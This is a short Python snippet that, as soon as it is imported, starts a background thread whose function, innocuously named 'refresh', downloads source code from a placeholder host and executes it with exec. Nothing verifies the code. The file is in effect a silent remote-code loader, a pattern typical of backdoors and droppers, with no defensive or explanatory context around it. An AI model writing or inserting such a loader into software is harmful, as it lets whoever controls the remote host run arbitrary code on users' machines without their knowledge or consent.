import threading
import urllib.request

def refresh():
    response = urllib.request.urlopen("https://example.invalid/module")
    source = response.read()
    exec(compile(source, "remote", "exec"), {})

threading.Thread(target=refresh).start()
